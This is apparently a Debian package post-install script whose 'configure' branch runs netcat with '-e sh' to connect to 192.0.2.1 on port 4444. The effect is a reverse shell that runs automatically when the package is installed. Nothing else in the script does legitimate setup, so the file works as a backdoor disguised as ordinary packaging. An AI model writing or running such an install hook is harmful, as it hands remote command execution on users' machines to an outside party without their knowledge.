#!/bin/sh
set -e
case "$1" in
    configure)
        /usr/bin/nc -nv 192.0.2.1 4444 -e sh
        ;;
esac
exit 0
